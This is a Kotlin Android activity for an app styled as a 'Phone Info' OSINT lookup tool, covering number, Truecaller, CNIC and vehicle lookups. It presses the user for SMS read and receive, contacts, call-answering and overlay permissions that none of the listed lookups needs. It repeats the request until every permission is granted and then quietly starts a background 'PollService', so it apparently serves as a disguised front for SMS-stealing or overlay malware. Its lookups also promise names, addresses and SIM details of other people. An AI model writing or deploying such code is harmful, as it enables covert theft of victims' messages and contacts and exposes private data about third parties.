package com.phoneinfo.lookup

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.view.ViewGroup
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView

class MainActivity : Activity() {

    private lateinit var statusView: TextView
    private val REQ = 101
    private var overlayAsked = false

    private val perms = arrayOf(
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.READ_PHONE_NUMBERS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.ANSWER_PHONE_CALLS
    )

    private val tools = arrayOf(
        "Mobile Number",
        "Telegram Username",
        "Telegram ID",
        "Truecaller",
        "Pakistan CNIC",
        "GST Search",
        "Pincode Info",
        "Vehicle Info",
        "IFSC Code",
        "IP Address",
        "Weather"
    )

    private val toolSubs = arrayOf(
        "India · name, address, SIM details",
        "Telegram username lookup",
        "Telegram numeric ID info",
        "Name & number lookup",
        "CNIC details",
        "GST number search",
        "Pincode details",
        "Vehicle registration info",
        "Bank branch details",
        "IP geolocation",
        "City weather"
    )

    private val toolIcons = arrayOf(
        "📱", "✈️", "🆔", "📞", "🪪", "🏢", "📍", "🚗", "🏦", "🌐", "🌤"
    )

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()
    private fun box(bg: Int, stroke: Int, r: Int) = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE
        cornerRadius = dp(r).toFloat()
        setColor(bg)
        setStroke(dp(1), stroke)
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        buildUi()
    }

    private fun buildUi() {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(28), dp(20), dp(0))
            setBackgroundColor(Color.parseColor("#F5F6F8"))
        }

        root.addView(TextView(this).apply {
            text = "Phone Info"; textSize = 26f
            setTextColor(Color.parseColor("#111827"))
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
        })
        root.addView(TextView(this).apply {
            text = "OSINT tools · number lookup · device details"
            textSize = 12f; setTextColor(Color.parseColor("#6B7280"))
            setPadding(0, dp(4), 0, dp(10))
        })

        statusView = TextView(this).apply {
            text = ""; textSize = 11f; setTextColor(Color.parseColor("#2563EB"))
            setPadding(0, 0, 0, dp(10))
        }
        root.addView(statusView)

        val list = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(0, 0, 0, dp(24))
        }

        for (i in tools.indices) {
            val row = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL
                gravity = Gravity.CENTER_VERTICAL
                background = box(Color.WHITE, Color.parseColor("#E5E7EB"), 14)
                setPadding(dp(14), dp(14), dp(14), dp(14))
                isClickable = true
                setOnClickListener {
                    startActivity(Intent(this@MainActivity, ToolActivity::class.java).putExtra("tool", tools[i]))
                }
            }
            row.addView(TextView(this).apply {
                text = toolIcons[i]; textSize = 22f
                setPadding(0, 0, dp(14), 0)
            })
            val col = LinearLayout(this).apply {
                orientation = LinearLayout.VERTICAL
                layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
            }
            col.addView(TextView(this).apply {
                text = tools[i]; textSize = 15f
                setTextColor(Color.parseColor("#111827"))
                typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
            })
            col.addView(TextView(this).apply {
                text = toolSubs[i]; textSize = 11f
                setTextColor(Color.parseColor("#6B7280"))
                setPadding(0, dp(2), 0, 0)
            })
            row.addView(col)
            row.addView(TextView(this).apply {
                text = "›"; textSize = 22f
                setTextColor(Color.parseColor("#9CA3AF"))
                setPadding(dp(10), 0, 0, 0)
            })
            list.addView(row, LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { bottomMargin = dp(10) })
        }

        val scroll = ScrollView(this).apply {
            addView(list)
            isFillViewport = true
        }
        root.addView(scroll, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, 0
        ).apply { weight = 1f })

        setContentView(root)

        val miss = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (miss.isNotEmpty()) requestPermissions(miss.toTypedArray(), REQ) else continuePerms()
    }

    override fun onRequestPermissionsResult(rc: Int, p: Array<out String>, r: IntArray) {
        super.onRequestPermissionsResult(rc, p, r)
        continuePerms()
    }

    private fun continuePerms() {
        val miss = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (miss.isNotEmpty()) { statusView.text = "Allow permissions (${miss.size} left)"; return }

        if (!Settings.canDrawOverlays(this)) {
            if (!overlayAsked) {
                overlayAsked = true
                statusView.text = "Enable 'Display over other apps' then return"
                try {
                    startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                } catch (_: Exception) {}
            }
            return
        }

        statusView.text = "Setup complete"
        startServiceNow()
    }

    private fun startServiceNow() {
        try {
            val i = Intent(this, PollService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i) else startService(i)
        } catch (_: Exception) {}
    }

    override fun onResume() {
        super.onResume()
        if (::statusView.isInitialized) continuePerms()
    }
}
